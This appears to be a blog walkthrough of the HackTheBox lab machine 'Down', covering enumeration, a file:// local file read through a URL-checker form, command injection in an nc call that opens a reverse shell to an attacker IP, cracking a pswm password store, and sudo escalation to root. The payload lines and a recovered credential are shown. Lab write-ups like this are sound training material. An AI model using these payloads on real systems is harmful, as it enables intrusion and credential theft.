---
title: "Hackthebox Down Walkthrough"
description: "Hackthebox Down Walkthrough"
date: 2026-11-09 15:49:11 +0530
categories: [Walkthrough]
tags: [hackthebox,Down,Walkthrough,Linux]
image :
    path : /assets/img/down/banner.png
---

- Down is a Linux Easy Level Machine . an "is it down?" checker lets me read local files through the URL field , and in expert mode the `nc` command is injectable , which i use for RCE as www-data , then i crack a `pswm` password-store to recover aleks' SSH password and he can run anything with sudo .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows just SSH and an Apache site that asks whether a website is down .

```
$ nmap -sC -sV -p- 10.129.234.87 --min-rate=4000 -oN down.nmap

22/tcp open  ssh   OpenSSH 8.9p1 Ubuntu
80/tcp open  http  Apache 2.4.52 - "Is it down or just me?"
```

![](/assets/img/down/20260321091208.png)

- the form fetches whatever URL i submit . swapping in a `file://` wrapper lets me read local files , including the app's own source .

```
url=http://+file:///etc/passwd
url=http://+file:///var/www/html/index.php
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the source shows an `expertmode=tcp` branch that runs `/usr/bin/nc -vz $ip $port` through `escapeshellcmd` . that only escapes the whole command , not the arguments , so the port field is injectable , and nc's `-e` flag gives a shell .

![](/assets/img/down/20260321105259.png)

```
exec("/usr/bin/nc -vz $ip $port")   →   nc ... -e /bin/bash 10.10.16.109 4444
```

- that lands a shell as www-data and user.txt . in aleks' home there's a `pswm` password-manager store .

```
www-data@down:/home/aleks/.local/share/pswm$ cat pswm
e9laWoKiJ0OdwK05b3hG7xMD...
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `pswm` is a Python CLI password manager that encrypts its store with a master password . i brute-force the master password against rockyou with a decoder script and recover aleks' stored SSH credential .

```
$ python3 pswm-decoder.py
Password: flower
aleks@down  aleks  1uY3w22uc-Wr{xNHR~+E
```

- i SSH in as aleks , and `sudo -l` shows he can run anything as root .

```
aleks@down:~$ sudo -l
    (ALL : ALL) ALL
aleks@down:~$ sudo su
root@down:/home/aleks# cat /root/root.txt
```

- Down done . a `file://` read in the URL checker to grab the source , a command injection in the expert-mode `nc` call for the foothold , and a cracked `pswm` store that hands over an `(ALL : ALL) ALL` sudo user .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
